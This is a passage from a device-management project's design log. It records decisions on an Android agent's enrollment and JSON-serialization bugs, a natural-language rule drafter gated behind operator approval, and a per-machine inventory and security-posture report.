ordered **before** `linux` because an Android device really is running a Linux kernel and a
caption mentioning both must not land with the servers. #22's `PRETTY_NAME` gap is unrelated
after all and stays open on its own.

### Rejected alternatives

- **Kotlin, the idiomatic choice.** It would rewrite enrollment, the offline buffer and the poll
  hold — the most dangerous code in the fleet — in a language nobody here maintains, for an agent
  that does less than either existing one. The protocol is the hard part; the platform code is
  not.
- **Matching the Windows agent's version so the fleet "looks consistent."** Every gate above
  would pass on a lie, and the console would offer a phone a ConPTY terminal.
- **`dataSync` as the foreground service type**, which is the closer description of the work.
  Since Android 15 it is capped at six hours in any 24, after which the system stops the service
  and the machine drops out of the console every night. `specialUse` where it exists (API 34+),
  `dataSync` below it, where the cap does not exist either.
- **Emulating `restart` by any available means.** There isn't one, and a command that appeared to
  work and did nothing would be worse than the refusal.

### Not done

**What the first real device settled**, on a Galaxy A15 / Android 16: battery temperature reads
and is the ONLY temperature available (all 26 thermal zones are denied even to `adb shell`,
not merely to an app); the foreground service runs as `specialUse`, the API-34+ branch; the
enrollment identity and machine name survive a reinstall signed with the same key; and the
SSAID really is per-signing-key -- the app's differs from the shell's, which is the concrete
proof that the keystore is fleet state.

**Still unverified: everything time-dependent.** Whether the service survives an OEM power
manager overnight, whether the boot receiver fires on Samsung's skin, and every command
except `rename`.

**Two design errors the device found, which review had not.** The notification status line
could not distinguish "reporting fine, waiting for its secret" from "cannot reach the hub" --
the exact question during a fresh install, and it now reports the link and the enrollment as
the separate facts they are. And `FleetClient` logged the missing-secret warning on every
30-second retry forever, which on a ring-buffered logcat steadily evicts everything else the
agent said.

`show_message` -- the one place a phone beats a PC -- is **done**, unreleased on `main`; see
*Messages to the person holding the device* below. FCM against the `push_*` columns already on
`api_tokens` is what would let the command loop stop holding a request every 25 seconds, and is
now the next thing worth doing here.

### Full trimming switched off System.Text.Json reflection · agent 0.2.3

**No Android device could enroll on 0.2.1 or the 0.2.2 beta, by QR or by setup screen.** Reported from a factory-reset
phone. The hardware validation above ran on 2026-09-07; `AndroidLinkMode=full` landed on
2026-09-09, and the csproj comment beside it said System.Text.Json was covered by the SDK's
trimming annotations. It was not: a fully trimmed app ships
`JsonSerializer.IsReflectionEnabledByDefault=false`, so every `JsonSerializer` call without
generated type info **throws** on the device and works on a workstation.

`AgentState.SaveIdentity` caught that throw and returned false; `FleetClient` discards an
identity it could not persist, by design, and retries in 30 seconds. So the hub minted an agent
row every half-minute and the device never kept one. The same throw stopped every
`/api/report` (the device never appeared in the console), every command poll and the update
manifest read -- which is why 0.2.1 cannot self-update out of it -- and `JsonArray.Add<T>` in
the capability report, which the heartbeat swallowed. The 0.2.2 beta (PR #60) fixed the
telemetry half alone with a `TelemetryJsonContext`, so a 0.2.2 device appeared in the console and
still never enrolled; `AgentJson` replaces that context and covers the rest.

**Fixed with one source-generated context (`AgentJson`)** that every typed read and write passes,
and **the test project now runs with reflection off**, which is what reproduced it: ten existing
and new tests failed with the device's exception before the fix. `JsonTrimmingTests` asserts the
switch is still off, so deleting the property cannot quietly restore the gap.

Rejected:

- **`JsonSerializerIsReflectionEnabledByDefault=true` in the app.** It compiles and is worse:
  the linker still strips the property metadata reflection reads, so an identity serializes as
  `{}` with no exception at all.
- **Dropping back to the default link mode.** Fixes it and puts five megabytes of BouncyCastle
  back into an APK every managed phone downloads on every release. Source generation costs one
  file.
- **Building the JSON by hand with `JsonObject` everywhere.** Reflection-free, but it turns
  four typed models into string keys spelled out at each call site, and the telemetry offline
  buffer would have to change shape to carry them.

**Hub side:** the orphan `agents` rows from every failed retry are pruned from hub 1.115.0 --
see *Orphaned enrollments from the 0.2.1 and 0.2.2 loop* below.

### Scheduled commands reach an Android device regardless of the version gates

**The assumption that `MIN_*_AGENT` keeps unsupported commands away from this agent was
wrong, and the first phone disproved it within a minute of enrolling.** Those gates are
console-side JavaScript: they stop an operator being OFFERED a button. Nothing runs them for
a command the hub's scheduler or rules engine dispatches, because those target a machine set
rather than a button. `fleet.py`'s `SCHEDULED_COMMANDS` -- `backup_files`, `restore_files`,
`install_patches`, `deploy_package` -- arrive anyway. The pilot device was inside a
fleet-wide backup profile and was sent `backup_files` immediately.

Agent side, those types now answer "cannot be run on Android" with the reason and the action,
rather than "not implemented", which would send an operator looking for a version that will
never exist. **The hub-side fix shipped in 1.98.0** — see *Machine capabilities* below, which
is the entry that closes this and the `_OS_MATCHES` gap above.

**Three things cost real time getting the first build out, recorded so they cost nobody else.**
The build machine's Oracle JDK 24 cannot be parsed by .NET Android 36 — the symptom is
`XA0034` followed by a `NullReferenceException` in `ResolveAndroidTooling`, which reads like a
broken SDK rather than a too-new JDK; `-t:InstallAndroidDependencies` provisions a usable
OpenJDK 17 alongside the SDK. `--` is illegal inside an XML comment, which this repo's house
style puts there by reflex and which bit the csproj, the manifest and `strings.xml` in turn.
And `<restriction android:title|description>` must be an `@string` reference, not a literal
(`APT2259`), which is the only reason `Resources/values/strings.xml` exists — it is not a
precedent for moving the agent's own English out of the code.

**Open parameter.** Whether an Android device belongs in the same Inventory list as the PCs at
all, or wants a view of its own. It reports the same shape and costs nothing to leave where it
is; the question becomes live the first time somebody sorts the fleet by CPU temperature and
finds a tablet's battery at the top.

### Orphaned enrollments from the 0.2.1 and 0.2.2 loop · hub 1.115.0

**0.2.1 and the 0.2.2 beta could not keep their identity, and the hub let them enroll forever.**
On a fully trimmed build `AgentState.SaveIdentity` failed (reflection JSON disabled), so
`FleetClient` discarded each token and enrolled again 30 seconds later. Every attempt succeeded: a
new `agents` row and a security-level `enroll` audit row, ~2,900 of each per device per day. The
agent is fixed in 0.2.3 (*Full trimming switched off System.Text.Json reflection*, above); this
entry is the hub side.

**What they cost.** Nothing an operator sees: every console read of `agents` is `DISTINCT`,
`GROUP BY machine` or `MAX(last_seen)`, so counts, enrolled badges, online status and the backup
roster are all correct, and `delete_machine` removes every row. The real costs are below the
surface. Each orphan is a live, unrevoked credential row. Every `/api/report` rewrites all of them
through `touch_last_seen`. And revoking the device's real `agent_id` would leave it reading as
enrolled through its orphans.

**Decision:** `fleet.prune_unauthenticated_enrollments`, run from the retention pruner. It deletes
a row only if its token never authenticated, it is over an hour old, it is not revoked, and a
strictly newer non-revoked row exists for the same machine. The newest enrollment always
survives, so `is_enrolled`, `enrolled_machines` and `list_agent_status` answer exactly as before.
`test_enrollment_prune.py` asserts that, not just the row count.

**"Never authenticated" needed a column of its own: `agents.last_auth`**, written only by
`authenticate_agent`. The migration backfills it from `last_seen` on any row that was ever seen
after enrolling, which errs toward keeping rows.

**Rejected:**

- **`last_seen = enrolled_at` as the orphan test**, the first sketch. It holds for a 0.2.1
  device's orphans, because 0.2.1's telemetry failed the same way and never reached
  `touch_last_seen`. It is already false for every 0.2.2 beta device: that build's reports
  worked while it kept looping, and each report rewrites `last_seen` on every row for the
  machine. It also breaks one report after a 0.2.1 device moves to a later build. The prune
  would match nothing on those devices and say nothing. The same goes for any future loop on a
  Windows or Linux agent, which always report.
- **Pruning every superseded row regardless of authentication.** Two PCs sharing a hostname,
  or an agent whose row is older than a stray re-enroll, would be deleted. Each would re-enroll
  on the next heartbeat and push its twin into the older slot. That is a daily churn, and the
  console would explain none of it.
- **Deleting the newest orphan too.** The machine would flip to "not enrolled" until the next
  attempt, and the duplicate-serial merge would lose its corroboration for a device that really
  does hold the secret.
- **Refusing re-enrollment hub-side** (for example, one enrollment per machine per minute). That
  is the endpoint a deleted machine must be able to reach (see *Agent re-enrollment* below), and
  the existing `10/minute` limiter already bounds abuse. A hub-side cap would also have hidden the
  0.2.1 bug instead of surfacing it.
- **Pruning the `enroll` audit rows.** `audit_log` is append-only by design, and bounding it is a
  `data.audit_retention_days` question for the whole trail, not a special case for one action.
- **Auditing each prune.** The rows' creation is already audited at security level, and a
  credential that never authenticated granted nothing whose removal needs a record.

**Not done.** Orphans that a report touched **before** hub 1.115.0 is deployed are backfilled as
authenticated and kept, because the report path has already made them indistinguishable from real
rows. That is **every 0.2.2 beta device's pile**, and any 0.2.1 device's pile once it has
reported on a later build. They are harmless and hold no usable credential. `delete_machine`
clears them if one device's pile ever matters, and the device re-enrolls cleanly on 0.2.3.
Orphans a loop creates after the deploy are pruned whether or not a report touches them.

### 0.3.0: a setup screen that leads with status, code enrollment, and four device-owner powers · hub 1.158.0

**What the owner reported (2026-10-20):** no phone appears on the Map or in its search; the app
has Android's default icon; the screen opens on the enrollment secret; and the agent does less
than it could.

**The map was empty for two reasons, and only one was the agent's.** 0.2.3 never asked for the
location permission (fixed on `main` before this, unreleased), so every locate answered
`unavailable`. And the map lists only rows with coordinates, so a phone that had answered
"unavailable" eleven times was absent from the map *and* the search, with nothing saying why.
`/api/location/fleet` now also returns `unlocated`: every in-scope machine that reports the
`locate` feature and has no fix, with its last attempt's status and detail, behind the same
`filter_rows` scope as the fixes. The map lists them under *Not located yet* with a Locate button.
**Periodic tracking was not added**; the on-demand design above is unchanged.

**Enrollment by one-time code.** The agent spends an onboarding code itself
(`POST /api/onboarding/redeem`, the route the Windows install script uses), through the same
`AgentLoops` gate as the secret retry. hub/onboarding.py rejected an agent-side code for Windows
because the install script does it there; a phone has no install script. The shared secret moved
under *Advanced*. No hub change.

**The setup screen is a layout resource with a status card and a checklist.** The old
docstring's "nothing here is ever redesigned" was the argument for building it in code; this is
the redesign. Text stays in C# English, as `values/strings.xml` records.

**New commands, all derived into the capability report as before:** `restart` (device owner,
`DevicePolicyManager.reboot`; answers first, reboots five seconds later at the earliest),
`wake_machine` as a relay, and `deploy_package` for APKs (device owner; sha256 pin required;
verified installed via `PackageManager` afterwards; refuses its own package). `restart`,
`deploy_package` and the old "an MDM can do it" message left `CommandDispatcher.Impossible` --
on a QR-provisioned phone this agent *is* that MDM. **New heartbeat blocks:** `network` (the
Wi-Fi adapter) and `posture` (screen lock, encryption, patch level).

**Hub side:** `packages.STEP_APK`. A package is Android exactly when it has an `apk` step, and then
it may have nothing else, every payload must be pinned and detection must be `none`. The
scheduler retires wrong-platform targets with the reason (`_platform_refusal`). Posture judges a
machine that sent the `mobile` area on `MOBILE_CHECKS` (session lock, encryption, a new `os_patch`,
CIS 7.3, `security.posture_patch_max_age_days` = 90) and everything else on the desktop checks.

Rejected:

- **AndroidX / Material Components for the new screen.** Megabytes on an APK every managed phone
  downloads on every release, for widgets the platform Material theme already draws -- the same
  argument that keeps Play Services out of locating.
- **Periodic location to fill the map.** It answers the symptom by reversing the one promise the
  location feature rests on. The empty map was a listing bug.
- **One package installing on both platforms**, branching at the agent. Two agents reading one
  recipe the same way is a correctness dependency nobody would test; two packages is the honest
  shape.
- **A placeholder MAC for unmanaged phones so they can relay.** `02:00:00:00:00:00` is every
  phone's answer, and the hub keys adapters by MAC; the fleet's phones would collapse into one
  adapter. Only device owners report one, via `getWifiMacAddress`.
- **Judging phones on every posture check.** Seven permanently grey Windows rows per phone, and
  a card that is mostly grey teaches people to ignore it.
- **The `bitlocker` block for phone encryption.** It would put a phone on the BitLocker card and
  make the console say "BitLocker" about an Android device.

**Not done:** none of 0.3.0 has run on a phone. The app project compiles (Release, trimmer
warnings as errors); the device-side checks are in *Owed locally*.

---

## ✅ 24. AI assistance — natural language over the rules engine   ·   hub 1.109.0; provider picker hub 1.110.0; API key field hub 1.111.0; staged drafts hub 1.113.0; **machine panel, fleet query and summary hub 1.120.0**

> **Hub 1.135.0:** the embedded drafter, fleet-query, machine-question and summary cards moved
> into the console assistant (#26). The routes and validators below are unchanged -- the
> assistant's tools call them.

A natural-language front end onto `rules.py`, not a second engine. The model is asked for the
**one-line expression string the existing parser already accepts**, so `parse_expression` →
`validate_condition` → `format_expression` hands back syntax checking, variable checking and a
canonical form to show the operator, for free. The variable catalog goes into the prompt from
`rules.catalog(db_path)` at request time rather than being typed into a prompt by hand, because
a hand-typed namespace is one that rots the first time somebody adds a custom field.

What it deliberately does not do: correlation, bundling and anomaly baselining stay in #17, and
local watchdogs stay in #20. The provider abstraction is the one #17's wording layer will use —
`ai.complete()`, speaking OpenAI-compatible chat completions, which is also what Ollama, vLLM
and LM Studio speak, so a LAN-only deployment and a hosted one differ by a base url. One
provider in the schema, one audit trail, off by default.

**Nothing reaches the fleet without an operator commit.** A draft is validated, summarised
deterministically (`format_expression` plus the catalog's own labels, never a second model call
— otherwise the operator is confirming a sentence rather than a rule), and previewed through the
existing `/api/rules/preview`, so "which machines match right now" is answered by the evaluator
that will actually run the rule. Scope is `rules.save_rule`'s `author_scope`, untouched: a
drafted rule can shrink relative to its author's reach but never grow past it. Every draft
keeps the English that produced it.

**Rejected: natural language to SQL.** It reads as the safe place to start and is the most
dangerous thing in the idea. Generated SQL cannot be passed through `access.filter_machines()`,
so an operator scoped to one department asks a question and is answered from the whole fleet.
The fleet-query surface targets the existing filter layer instead.

**Rejected: a rule shape authored by the model.** The engine's own text expression is already
the narrower interface and already has a validator; a second authoring format would need its
own, and the two would eventually disagree.

**What the source plan assumed and this hub does not have.** Written down rather than dropped,
because the drafter's refusals should read as *not yet* rather than as *never*:

- **`disable_usb` does not exist, and will.** "Block USB on the HR machines" needs a command
  type with no executor behind it. It is a policy write, so it belongs with `policy.py` and a
  `*Executor.cs`, gated on `manage_device_policy`, and it needs an agent MINOR because the
  console would gate on it. Not stubbed in the meantime: a command type with no executor is a
  refusal nobody can act on.
- **`lock_account` does not exist, and will.** A directory write rather than a fleet command,
  so it lands with #4 and not on the command channel.
- **Tags do not exist.** A target is `all`, an explicit list, an AD OU, or a custom field, and
  "the servers" is a custom field today. A first-class tag is worth having and is not assumed
  here.
- **A schedule is not a rule.** `fleet.SCHEDULED_COMMANDS` sits inside
  `RULE_FORBIDDEN_COMMANDS`, so "reboot the workstations every Sunday at three" cannot be
  expressed as a rule at all, and the drafter has to say so rather than produce one that never
  fires.
- **Per-process variables do not exist.** The `proc` group is a count, a core count and total
  memory, and it resolves only while somebody has the Processes card open; process commands are
  forbidden in rules besides. "Kill anything over 80% for ten minutes" fails on both halves.
- **History is pruned at thirty days** by `data.retention_days`, so anything that learns from it
  needs rollups written before the pruner runs. That is #17's problem and is noted there.

**A draft is a SET of rules, one per stage** (1.113.0). The first version asked the model for
one rule and got what it asked for: "warn after five days of uptime and force a restart after
ten" came back as `sys.uptime_days > 10` with a reboot and the warning half silently gone. That
is the worst possible shape of the answer — the surviving rule looks correct, nothing in the
console says a stage was dropped, and the stage that was dropped is the one that would have
told somebody before their machine restarted. The engine has no schedule and no escalation
timer, so two thresholds are genuinely two rules; the prompt now says so, the envelope carries
a list, and the drafter teaches `show_message` with its `on_response` map so "ask first, reboot
if they agree" is expressible at all. A set is validated all-or-nothing and **committed one
stage at a time**: the gentle rule and the one that reboots somebody are not the same decision,
and a single button creating both would put a forced restart behind a click aimed elsewhere.

**Rejected: an escalating rule type in the engine.** A second timer next to `for_seconds`,
`cooldown_seconds` and `snoozed_until` — "after 5 days do this, after 10 do that" as one row —
is where staged alerting products go to die: four interacting time semantics per rule, none of
them visible in the one-line expression an operator reads, and a preview that can no longer
answer "what happens now". Two rules with two conditions are already the feature, they preview
and fire through code that exists, and each can be disabled on its own.

Two of the open parameters below are now decided. A draft **is** a stored row, keyed to its
author, capped per author and pruned after a week — the browser holding it would have lost a
half-finished rule to a refresh, and the stored English is what makes a drafted rule auditable
six months later. A refinement re-sends **only the current draft's canonical expressions**, not
the conversation: a refinement edits rules that already parsed, and replaying the model's
earlier prose invites it to re-open a decision the operator has already accepted. Every stage
goes back, not the one on screen — "make it 7 days" shown one rule of two is answered with one
rule, and the other quietly disappears.

Configuration is a provider by NAME, not a url: Ollama, LM Studio, vLLM, OpenAI, OpenRouter,
or a custom address. They all speak one wire shape, so the choice picks where prompts go
rather than how they are sent, and the url a preset carries cannot drift from the choice above
it. The model box is fed by the provider's own `/v1/models`, cached per provider and refreshed
on request — read from the cache to draw the page, never over the network, because a Settings
page that reaches a third party to render is one that hangs when the third party does. The box
stays FREE TEXT with the list as suggestions: a gateway can serve a model this hub has never
heard of, and an enum would make that unconfigurable.

The provider's API key is set from the same tab and written to `.env`, never to the settings
table — `settings.py` holds no secrets, and a provider key is exactly the value that rule exists
for. The console never reads it back: the hub reports whether a key is set and nothing else,
and the audit row records that it changed without recording what to. A key containing a line
break is refused outright, because it is written as one line of a file that also holds
`ALLOWED_EMAILS`.

The console half is on the Rules page, above the rule list, and hidden unless the feature is
both switched on and configured. Describe, adjust, then per stage: preview through the existing
`/api/rules/preview` and create — which stores that rule **disabled** and opens it in the
ordinary rule editor, so the last thing between a sentence and the fleet is somebody reading
the normal form and pressing Enable. The stages not yet created stay on the card.

### The three answering surfaces · hub 1.120.0

Describe, adjust, preview and create were built at 1.109.0; the machine chat panel, the fleet
query and the daily summary were stubs in `ai.py` until 1.120.0. All three are built now, and
each draws the same line in a different place: **between what the hub computed and what the
model said.**

**The machine panel sends an allow-list, not a deny-list.** `ai.send_machine_names` is off by
default, and the filter it drives lists the text variables that are safe to send
(`ai.SHAREABLE_TEXT`: status, agent version, model, manufacturer, the BIOS strings, the AD OS)
rather than listing the ones that are not. Numbers and booleans pass unconditionally — a
temperature identifies nobody, and redacting it would leave the panel with a privacy setting
and no feature. **Rejected: a deny-list of the identifying variables.** It has to be extended
every time an operator adds a custom field, a probe or a derived variable, and the cost of
forgetting once is an owner's name arriving at a hosted provider with nothing in the console
to notice it by. The allow-list fails the other way, as a slightly thinner answer. **Also
rejected: redacting by matching values against the machine list**, which misses every
identifier the hub did not think of first.

**The panel hands the snapshot BACK with the answer, and the card renders both.** Everything
else the console shows a model's output for is checked by the engine before it arrives — an
expression that did not parse never reaches the page. A paragraph cannot be checked that way,
so the numbers it claims to be about sit underneath it. An answer citing
`metric.cpu_load_pct = 96` beside a row reading 12 is caught in a glance, and nothing else
would catch it. **Rejected: a second model call checking the first** — that is two guesses,
not a check. **Rejected: a conversation thread.** The readings move and a transcript does not,
so a refinement would be edited against values that were true four minutes ago.

**The fleet query is answered by the evaluator.** The model writes one expression; the engine
resolves the targets, applies `access.in_scope` BEFORE evaluation, and answers. A machine out
of reach is never resolved, so it cannot appear in a tally either — the property text-to-SQL
could not have had. The console shows the canonical expression above the answer, because an
answer with no visible question is one nobody can disagree with.

**The summary computes every figure and asks only for the sentence around them.** Alert
episodes come from a new `alerts.episodes_between`, rule fires from a new
`rules.fires_between`, both filtered by the same scope predicate, and `ai.summary_lines`
renders them with no model anywhere near. Only the covering note is a completion. That
ordering has a consequence worth stating: **a provider that is off, unreachable or out of
credit costs the sentence and nothing else** — the report still arrives, and the console says
what is missing. A summary that existed only as prose is the one that gets an invented figure
quoted into a change ticket.

Two details that were wrong on the first pass, kept written down. The fires query is its own
function rather than `rules.list_fires` with a limit, because a count computed off a capped
read is wrong exactly on the busiest day and arrives looking like every other number. And both
window queries are **closed at both ends**: `end` is always "now", and a half-open window drops
whatever was raised in the second the report was asked for, which is the event somebody is most
likely reading the report because of.

Where each one lives: the machine panel is a fold on the machine page's Overview; the fleet
query is a card on the Rules page, because it answers over that namespace with that evaluator,
and it is gated on `view` rather than `manage_rules` since asking is reading; the summary is a
fold on the Alerts page, which is the page it is a reading of.

**Correlation is still #17's, and is deliberately not faked here.** The summary counts what was
raised, cleared, fired and left open; it does not say "these nine alerts are one switch". That
grouping is a statistic over the history table rather than a model's opinion, and a made-up
grouping is the one error in a report nobody can check. When #17 lands it becomes one more
section of `ai.summary_figures`, computed the same way.

**The API key left the resolved provider config at 1.132.0.** `ai.provider_config()` used to
return it in the dict beside its error string, so the error an operator reads and the credential
a request carries came out of the same `return`. Nothing leaked, and that is the point: any
reader had to prove by hand that the two halves stayed apart, and CodeQL — which cannot — read
every `error` unpacked from an `ai.*` entry point as the key itself and failed the branch that
printed one in a test name. `complete()` and `refresh_models()` take the key as their own
parameter now and build the one header that needs it; `/api/ai/status` still lists its fields
one at a time, which is belt and braces rather than the guard it used to be. *Rejected: renaming
the test variables and leaving the shape*, which silences the scanner and keeps the thing that
made the alert plausible.

**A key never crosses the network in clear, even where a prompt may.** `check_provider_url` has
always allowed plaintext `http://` to a private address — `ai.allow_private_endpoint` defaults on,
and the recommended deployment is Ollama on loopback — and that decision was made about prompts.
`ai.check_key_transport` draws the line differently for the credential: a prompt seen on the wire
is a disclosure bounded by that prompt, while a Bearer token seen on the wire is replayable by
whoever saw it, on somebody else's bill, until the key is rotated. Loopback stays exempt, because
nothing leaves the machine and that deployment has no key anyway. The one configuration this
refuses is a provider on `http://` elsewhere on the network *with* an API key set.
*Rejected: withholding the key and sending the request regardless*, which answers with the
provider's own 401 and points an operator at regenerating a credential that was never at fault.
Raised by a review bot on PR #84, on lines that change had just written.

**Open parameters.** How much telemetry may leave the hub by default — `ai.send_machine_names`
starts off, which is right for a hosted provider and probably wrong for one on the same LAN.
Whether `SHAREABLE_TEXT` should become operator-editable rather than a constant, once somebody
has a custom field they actively want sent. Whether the drafter belongs anywhere other than the
Rules page once #17's wording layer exists.

---

## 🚧 25. Inventory report — one device sheet, and the collection it still needs   ·   A + B hub 1.133.0 · B agent 3.38.0 · **D security posture hub 1.134.0**, agent half owed as 3.39.0

Everything the hub knows about one PC, on one page, printable and exportable: what a Kaspersky
export, a LOGINventory sheet or a PDQ Inventory report hands a helpdesk when somebody asks
"what is this machine, and what is on it". Asked for directly, not from the PRD triage.

### Built · hub 1.133.0 — phases A and B, and what is still owed

**A (the sheet) and B (installed software) are built together on one branch, as planned, and
the hub half is shipped in 1.133.0.** `reports.py` / `reports_web.py` join the tables below into
one sheet per machine; `software.py` / `software_web.py` store and serve the Windows inventory;
the agent half is `agent/src/TempMonitorAgent/Software/` (`SoftwareReader` +
`SoftwareInventoryReporter`), wired into the inventory loop and the heartbeat, and
`DeployPackageExecutor` invalidates it on every exit. Console: a **Report** tab on the machine
page, a printable page at `/reports/machines/<machine>`, a **Reports** page at `/reports` (device
group, search, or rows ticked on Devices → **Report selected**) with JSON and per-section CSV
exports, and a fleet **software catalog** under it.

**Owed, and none of it can be done from a Linux container:**

1. ~~**Cut the agent release**~~ -- **done: B shipped in agent 3.38.0 on 2026-09-30.** Phase D's
   agent half is owed as 3.39.0; see *Owed locally* at the top.
2. ~~**Run `dotnet test agent/TempMonitorAgent.slnx` on Windows.**~~ **Done 2026-10-02, all
   537 passed.** The original note: `SoftwareInventoryTests.cs`
   compiles clean from Linux (`-p:EnableWindowsTargeting=true`) and has never executed. Check
   `git status` afterwards for rewritten `tests/fixtures/*.fhb`.
3. **First contact on a real PC**: that HKU enumeration from LocalSystem sees every signed-in
   profile, what an FSLogix or roaming profile looks like there, how long the walk takes on a
   machine with thousands of registered MSI patches, and that the Programs-and-Features filter
   lists what the Control Panel lists (compare the two side by side on one PC).
4. **Print a sheet** from Chrome and Edge and check `reports.css`'s print rules on paper -- that
   was checked in headless Chromium on screen only.

**Decisions taken while building it, each with the alternative it beat:**

- **No `MIN_SOFTWARE_AGENT` constant, and so no agent number written into the hub.** This entry
  used to plan one, and then spent a paragraph on why naming the MINOR in advance is a trap.
  The hub does not need it: `machine_software_state` has a row only once an agent has sent a
  report, so "no row" IS "this agent is too old or has not checked in", exactly as
  `machine-bitlocker.js` argues for its own card. A version constant would have to name a
  release that has not been cut, and would be wrong for every Linux and Android machine
  anyway. The capability-report route stays open for when a gate is genuinely needed.
- **A state table beside the rows** (`machine_software_state`), rather than inferring
  `reported_at` from the rows as `apps.py` does. On Android no device has zero packages; a
  Windows report whose every entry was filtered out is rare but real, and inferring from rows
  would make it indistinguishable from an agent that never spoke.
- **Per-user software: loaded hives only** (was an open parameter below). Mounting every
  `NTUSER.DAT` means mounting hives under profiles somebody may sign into mid-scan, which is
  the thing `HiveMount` does carefully and only for a backup. A signed-out user's per-user
  installs appear when they next sign in.
- **A read that cannot open HKLM throws rather than reporting an empty list.** The hub stores
  an empty list as "nothing installed", and one failed registry open must never send it.
- **Every section carries a status** -- `ok`, `waiting` (with `agent_report`, `agent_update` or
  `directory`) or `not_collected` (`phase_c`, `phase_d`) -- and the console words each one. The
  Hardware and Security sections print the phase C / D sentence even when they have data,
  because a sheet silent about DIMMs reads as a PC with none.
- **Patches got a scan marker** (`machine_patch_state`, `patches.scanned_at`). The first cut
  printed a fully patched PC as "not reported yet", because `machine_patches` has zero rows for
  both that and a PC that never scanned. Each ingest now records when it happened, including an
  empty one, so the sheet can say "none pending" and the summary CSV writes 0 rather than blank.
  Existing hubs have no markers until each machine's next scan (six-hourly at most).
- **Two things are left OFF the sheet** because their own pages gate them higher than `view`:
  BitLocker escrow bookkeeping (`read_recovery_keys`) and backup history (`manage_backups`). The
  sheet shows posture and "has a recovery password", never protector ids.
- **CSV is built on the hub** (the browser never holds every sheet), neutralised cell by cell,
  and an unreported count is **blank, not 0**, so a spreadsheet total does not count a silent PC
  as patched. A selection over 1000 machines is refused rather than truncated.
- **The print order is sent explicitly** (`order`): Flask's `jsonify` sorts object keys, and
  the first version printed Capabilities above Identity.
- **Plain CSS for the sheet** (`reports.css`), not Tailwind utilities: its markup is built in
  JS strings, and a class that only appears there is one the next `build_css.ps1` run has to be
  trusted to find.

### Built · hub 1.134.0 — phase D, the security half

**Security posture, as evidence for the CIS Controls v8.1.2 IG1 safeguards.** Asked for after a
read of the CIS guide: of IG1's 56 safeguards about 26 are process and training, 5 belong to other
products (identity-provider MFA, DNS filtering, network gear), and 25 are endpoint facts an RMM
can evidence. About 15 of those were already covered (inventory, discovery, software, patching,
BitLocker, backups, event logs); this closes most of the other ten. Gap 4 (licensing) is still
open, so the entry stays 🚧.

Agent: `Security/PostureReader.cs` + `PostureInventoryReporter.cs`, hourly on the inventory loop,
change-only, acknowledged only once the hub stored it (`posture_rejected`, the software block's
pattern). Hub: `posture.py` / `posture_web.py` over one `machine_posture` document per machine;
a **Security posture** card on the machine page, a checks table in the sheet's Security section
(replacing the "phase D" sentence), a fleet table on Reports, and a `posture_failed` column in
the summary CSV. Ten checks: antivirus 10.1, signatures 10.2, AutoRun 10.3, firewall 4.4/4.5,
screen lock 4.3, default accounts 4.7, administrators 5.4, encryption 3.6 (read from #19's
BitLocker report, not collected twice), Secure Boot and TPM (no IG1 number).

**Decisions, each with the alternative it beat:**

- **The agent reports facts; the hub judges.** Thresholds are settings
  (`security.posture_signature_max_age_days` 7, `security.posture_lock_max_seconds` 900,
  `security.posture_admin_allowlist` empty). Judging on the agent would make tightening a policy
  an agent release.
- **Three results, never two.** `unknown` is grey and never counted as pass or fail; a machine
  with no posture at all is counted once as "not reported" on Reports, not as ten unknowns.
- **Antivirus is judged across every registered product.** The first real reading had Defender
  "Not running" beside an enabled Kaspersky; judging Defender alone would have failed every PC
  with a third-party product, and a passive Defender's stale signatures are not a finding.
- **The firewall through `HNetCfg.FwPolicy2`, not `MSFT_NetFirewallProfile`.** The WMI class reads
  the persistent store, not what a GPO puts in force.
- **Administrators by SID and NetLocalGroupGetMembers**, not by name and not `Win32_GroupUser`:
  the group is "Administradores" on a Spanish install, and the association class can walk a
  whole domain.
- **The allowlist is empty by default.** Built-in Administrator, Domain Admins (RID 512) and Entra
  role groups (S-1-12-1, kind group) are always sanctioned; anything else is a finding until an
  operator names it. A shipped default would be this product deciding who is trusted.
- **An enabled built-in Administrator fails 4.7** even where LAPS manages its password. CIS
  accepts "make it unusable" as an alternative; FleetHub cannot see LAPS, so it reports what it
  can see and the operator decides.
- **No capability of its own.** `view` + scope, like the encryption card and the sheet.

**Rejected:** one "compliant" boolean per PC (hides which safeguard failed); enforcing from the
reporter (changes PCs on a timer nobody approved -- Rules and Packages do that on purpose); a
table per area (the posture is read, replaced and judged as one document, like `machine_bios`);
a `software.*`-style rules variable in this slice (natural next step, built the way #16's
`event.*` variables were).

**First contact, on the build machine, unelevated:** Kaspersky enabled and current, Defender
passive, private and public firewall profiles off, a 30-minute screen saver, the built-in
Administrator enabled, two domain support groups in Administrators, Secure Boot on, TPM "Access
denied" (LocalSystem will read it). Every one of those is a real finding the checks reported as
expected. Read took 5.3 s.

**Not done in this slice:** phase C; phase D's licensing half (gap 4); a Linux-agent or Android-agent software reader (the
Android `apps` section already appears on a phone's sheet); a snapshot/diff of two sheets
(still an open parameter); backup status on the sheet (gated, see above).

**The hub already holds most of a device sheet and has nowhere to print it.** Nine tables carry
per-machine facts, each behind the page that needed it, and no route joins them:

| What | Where it already lives |
|---|---|
| Name, manufacturer, model, serial, service tag, asset tag | `machine_info` (`app.py`) |
| OS caption/version/build/arch, boot time, uptime, channel | `machine_info` |
| AD DN, OU, owner, `operatingSystem`, last logon, disabled | `machine_info`, synced by `directory.py` |
| Operator-defined fields (owner, site, cost centre) | `custom_fields` (`rules.py`) |
| Per-adapter MAC, IP, prefix, kind, link, WoL; fast startup | `machine_nics` / `machine_network` (`wake.py`) |
| BIOS vendor, version, interface, password set, every attribute | `machine_bios` (`bios.py`) |
| Available OS and winget updates | `machine_patches` (`patches.py`) |
| Logon sessions and display outputs | `remote_inventory` (`remote.py`) |
| What this platform can be asked to do | `machine_capabilities` (`capabilities.py`) |
| Volume used/total, CPU/GPU/memory load, temps, fans, watts | `readings.sensors_json` + the metric columns |
| Backup profiles, last location, group membership | `backups.py`, `location.py`, `device_groups.py` |

So the first phase of this feature collects nothing. It is a join and a template, which is why
it is built first — but **A and B ship together, as one release pair**, rather than the sheet
going out alone. A sheet whose Software section is empty on every machine is the sheet nobody
prints twice, and the fleet would learn that before the section ever filled.

**What the reference products have that this one cannot yet answer.** Four gaps, in the order
a helpdesk actually hits them:

1. **Installed software. There is none for Windows.** `machine_apps` is the Android inventory
   (roadmap #23 phase D), and `winget upgrade` in `PatchScanner` names only what is
   *upgradable* — a machine with a fully patched Acrobat 2017 is invisible to it. This is the
   first column of every product named above and the one that answers licence audits, "who
   still has the old VPN client", and "what did that user install". The reader is half
